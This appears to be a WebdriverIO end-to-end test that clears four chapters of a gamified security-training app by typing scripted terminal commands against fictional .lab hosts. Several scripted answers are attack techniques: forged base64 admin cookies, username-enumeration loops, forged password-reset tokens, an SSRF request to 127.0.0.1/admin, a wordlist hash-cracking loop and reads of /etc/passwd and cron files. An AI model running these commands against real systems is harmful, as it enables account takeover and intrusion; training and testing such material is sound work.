import { $, browser, expect } from "@wdio/globals";
import { go, run, send, shot, skipPluginWait, terminalReady, trackCount } from "../helpers";

// 새 챕터(Crypto, Auth, Server, Foothold)를 실제 앱에서 처음부터 보스 격파까지 푼다.

const chapters = [
  {
    title: "Crypto",
    first: "crypto-encoding",
    boss: "CRYPTHOOD",
    stages: [
      [
        "echo aG9vZC13aWZpLTIwMjYh | base64 -d > wifi.txt",
        "echo 73773072642d6f662d686f6f64 | xxd -r -p > admin.txt",
        "echo ZBBAYVTUG-77 | tr 'A-Za-z' 'N-ZA-Mn-za-m' > backup.txt",
      ],
      [
        "file usb/*",
        "echo receipt.jpg > fake.txt",
        "strings usb/player.bin | grep license",
        "echo HK-7Q2-LUNA > key.txt",
        "strings usb/holiday.jpg | grep GPS > gps.txt",
      ],
      [
        "grep -r PASSWORD app",
        "echo cookie-jar-9 > db.txt",
        "echo hk_live_5Zt9Qm > token.txt",
        "echo Pumpkin-2025 > admin.txt",
        "chmod 600 app/.env",
      ],
      [
        "curl -c jar -d 'id=rookie&pw=hood1234' hood.lab/login",
        "grep token jar | awk '{print $7}' | base64 -d > token.txt",
        'curl -b "token=$(echo -n \'{"user":"rookie","role":"admin"}\' | base64)" hood.lab/admin > admin.txt',
        'curl -b "token=$(echo -n \'{"user":"rookie","role":"admin"}\' | base64)" hood.lab/v2/admin > v2.txt',
      ],
    ],
    solution: [
      "echo cmF2ZW4tZG9vci04OA== | base64 -d > report/door.txt",
      "file laptop/pictures/*",
      "echo team.jpg > report/fake.txt",
      "echo hk_live_31ZQ > report/key.txt",
      "echo nabi-db-2025 > report/db.txt",
      'for w in $(cat laptop/project/words.txt); do if [ "$(echo -n $w | sha256sum | cut -d\' \' -f1)" = "$(cat laptop/project/staff.hash)" ]; then echo $w > report/staff.txt; fi; done',
      "curl -c jar -d 'id=staff&pw=midnight-oil' vault.lab/login",
      'curl -b "token=$(echo -n \'{"user":"staff","role":"admin"}\' | base64)" vault.lab/ledger',
      "echo 198.51.100.87 > report/ip.txt",
      "chmod 600 report/staff.txt",
    ],
  },
  {
    title: "Auth",
    first: "auth-enum",
    boss: "HOODAUTH",
    stages: [
      [
        "curl -d 'id=nobody&pw=x' hood.lab/login > no.txt",
        'base=$(curl -s -d "id=zz&pw=x" hood.lab/login)',
        'for n in $(cat names.txt); do if [ "$(curl -s -d "id=$n&pw=x" hood.lab/login)" != "$base" ]; then echo $n >> found.txt; fi; done',
        "curl -d 'id=hana&pw=x' hood.lab/v2/login > v2.txt",
      ],
      [
        "echo sora > victim.txt",
        "curl -c jar -d 'id=sora&pw=Welcome2026' hood.lab/login",
        "curl -b jar hood.lab/me > me.txt",
        "curl -s -o /dev/null -w '%{http_code}' -d 'pw=Welcome2026' hood.lab/v2/password > v2.txt",
      ],
      [
        "curl -d 'id=rookie' hood.lab/reset",
        "echo cm9va2llOjIwMjYxMjA5 | base64 -d > token.txt",
        'curl "hood.lab/reset?token=$(echo -n owner:20261209 | base64)" > owner.txt',
        'curl "hood.lab/v2/reset?token=$(echo -n owner:20261209 | base64)" > v2.txt',
      ],
      [
        "echo /otp > step.txt",
        "curl -c jar -d 'id=mina&pw=mina-pass-7' hood.lab/login",
        "curl -b jar hood.lab/home > home.txt",
        "curl -c jar2 -d 'id=mina&pw=mina-pass-7' hood.lab/v2/login",
        "curl -s -o /dev/null -w '%{http_code}' -b jar2 hood.lab/v2/home > v2.txt",
      ],
    ],
    solution: [
      'base=$(curl -s -d "id=zz&pw=x" member.lab/login)',
      'for n in $(cat case/names.txt); do if [ "$(curl -s -d "id=$n&pw=x" member.lab/login)" != "$base" ]; then echo $n >> report/accounts.txt; fi; done',
      "echo sora > report/victim.txt",
      "curl -c jar -d 'id=sora&pw=Welcome2026' member.lab/login",
      "curl -b jar member.lab/home > report/home.txt",
      "echo manager > report/owner.txt",
      'curl "member.lab/reset?token=$(echo -n manager:20261209 | base64)" > report/reset.txt',
      "echo 203.0.113.66 > report/ip.txt",
      "chmod 600 report/reset.txt",
    ],
  },
];

chapters.push(
  {
    title: "Server",
    first: "server-webshell",
    boss: "SERVERHOOD",
    stages: [
      [
        "grep cmd= access.log",
        "echo avatar.php > shell.txt",
        "echo 203.0.113.50 > ip.txt",
        "grep -rl 'system(' /var/www/shop",
        "echo /var/www/shop/assets/.thumb.php > hidden.txt",
        "mv /var/www/shop/uploads/avatar.php evidence/",
        "mv /var/www/shop/assets/.thumb.php evidence/",
      ],
      [
        "curl -s -o /dev/null -w '%{http_code}' shop.lab/admin > direct.txt",
        "curl 'shop.lab/preview?url=http://127.0.0.1/admin' > admin.txt",
        "echo BK-7f21-cocoa > key.txt",
        "curl 'shop.lab/v2/preview?url=http://127.0.0.1/admin' > v2.txt",
      ],
      [
        "nmap -sV -p 8080 web",
        "echo 1.2.0 > ver.txt",
        "echo imgkit > vuln.txt",
        "echo yamlite >> vuln.txt",
        "sed -i 's/imgkit==4.2.1/imgkit==4.3.0/' requirements.txt",
        "sed -i 's/yamlite==5.3.0/yamlite==5.4.0/' requirements.txt",
      ],
    ],
    solution: [
      "grep POST case/access.log | awk '{print $1}' > report/ip.txt",
      "grep -rl 'system(' /var/www/bean | sort > report/shells.txt",
      "mv /var/www/bean/uploads/receipt.php /var/www/bean/static/.logo.php report/evidence/",
      "curl 'bean.lab/preview?url=http://127.0.0.1/admin' > report/admin.txt",
      "curl -s -o /dev/null -w '%{http_code}' 'bean.lab/v2/preview?url=http://127.0.0.1/admin' > report/v2.txt",
      "echo imgkit > report/vuln.txt",
      "chmod 600 report/admin.txt",
    ],
  },
  {
    title: "Foothold",
    first: "foothold-enum",
    boss: "FOOTHOOD",
    stages: [
      [
        "id > me.txt",
        "grep 'sh$' /etc/passwd | cut -d: -f1 > users.txt",
        "find /home -type f -perm -o+r",
        "echo Latte-Tiger-88 > pw.txt",
      ],
      [
        "cat /etc/cron.d/*",
        "echo /opt/jobs/cleanup.sh > file.txt",
        "echo /srv/tools/backup.sh > dir.txt",
        "echo 5 > every.txt",
      ],
      [
        "echo sysbak > uid.txt",
        "echo x@203.0.113.50 > key.txt",
        "echo /var/tmp/.cache/agent > svc.txt",
      ],
      [
        "echo app/login.sh > changed.txt",
        "echo 203.0.113.50 > ip.txt",
        "cp app/login.sh evidence/",
        "cp backup/login.sh app/login.sh",
      ],
    ],
    solution: [
      "echo 198.51.100.61 > report/ip.txt",
      "echo support > report/account.txt",
      "echo kali@h4x > report/key.txt",
      "echo /var/tmp/.sys/update.sh > report/cron.txt",
      "echo 192.0.2.200 > report/dest.txt",
      "echo /srv/app/pay.sh > report/changed.txt",
      "cp /var/tmp/.sys/update.sh report/",
      "chmod 600 report/update.sh",
    ],
  },
);

async function resize(width: number, height: number) {
  await browser.setWindowSize(width, height);
  await browser.waitUntil(
    async () => Math.abs((await browser.execute(() => innerWidth)) - width) < 3,
    { timeoutMsg: `창 너비 ${width}로 바뀌지 않음` },
  );
  await browser.pause(300);
}

/** 챕터 카드 줄을 끝까지 민다(새 챕터는 오른쪽 끝에 있다). */
const scrollCards = () =>
  browser.execute(() => {
    const row = document.querySelector<HTMLElement>(".chapter-row")!;
    row.style.scrollSnapType = "none";
    row.scrollLeft = row.scrollWidth;
  });

describe("새 챕터 Crypto·Auth·Server·Foothold", () => {
  before(async () => {
    await skipPluginWait();
    await resize(1280, 828);
    await go("설정");
    await $("button=전체 초기화").click();
    await $("button=계속").click();
    await $("button=모두 삭제").click();
    await expect($("button=전체 초기화")).toBeDisplayed();
    await go("미션");
    await $("button=첫 미션 시작").click();
    await terminalReady();
  });

  for (const c of chapters) {
    it(`${c.title}의 STAGE를 모두 깨고 ${c.boss}를 격파한다`, async () => {
      await go("미션");
      expect(await trackCount(c.title)).toBe(`0/${c.stages.length}`);
      const first = $(`a[href="/missions/${c.first}"]`);
      await first.scrollIntoView({ block: "nearest", inline: "center" });
      await first.click();
      for (const [i, commands] of c.stages.entries()) {
        await expect($(`p=STAGE 0${i + 1}`)).toBeDisplayed();
        await terminalReady();
        for (const cmd of commands.slice(0, -1)) await run(cmd);
        // 마지막 줄은 CLEAR 연출이 화면을 밀어 올려 프롬프트 수로는 기다릴 수 없다.
        await send(commands.at(-1)!);
        await $("button=다음 스테이지").waitForExist({ timeout: 10_000 });
        await $("button=다음 스테이지").click();
      }
      await expect($(`p=BOSS STAGE · ${c.boss}`)).toBeDisplayed();
      await terminalReady();
      for (const cmd of c.solution) await run(cmd);
      await shot(`boss-${c.boss.toLowerCase()}`);
      await $("button=확인").click();
      await $("button=채점").click();
      await expect($("p=CLEAR")).toBeDisplayed();
      await expect($("h1")).toHaveElementProperty("textContent", "미션");
      expect(await trackCount(c.title)).toBe(`${c.stages.length}/${c.stages.length}`);
    });
  }

  it("챕터 카드 줄, 홈, 여정 보기를 남긴다", async () => {
    for (const [w, h, size] of [
      [1280, 828, "1280x800"],
      [1100, 628, "1100x600"],
    ] as const) {
      await resize(w, h);
      await go("설정");
      await go("미션");
      await scrollCards();
      await browser.pause(600);
      await shot(`new-chapters-cards-${size}`);
      await $('nav[aria-label="주 메뉴"] a[href="/home"]').click();
      await expect($("h1")).toBeDisplayed();
      await shot(`new-chapters-home-${size}`);
      // 챕터가 늘어도 홈은 가로로 넘치지 않는다.
      expect(
        await browser.execute(
          () => document.documentElement.scrollWidth <= document.documentElement.clientWidth + 1,
        ),
      ).toBe(true);
    }
    await go("미션");
    await $('label[title="경로 보기"]').click();
    await shot("new-chapters-path");
    await $('label[title="카드 보기"]').click();
  });
});
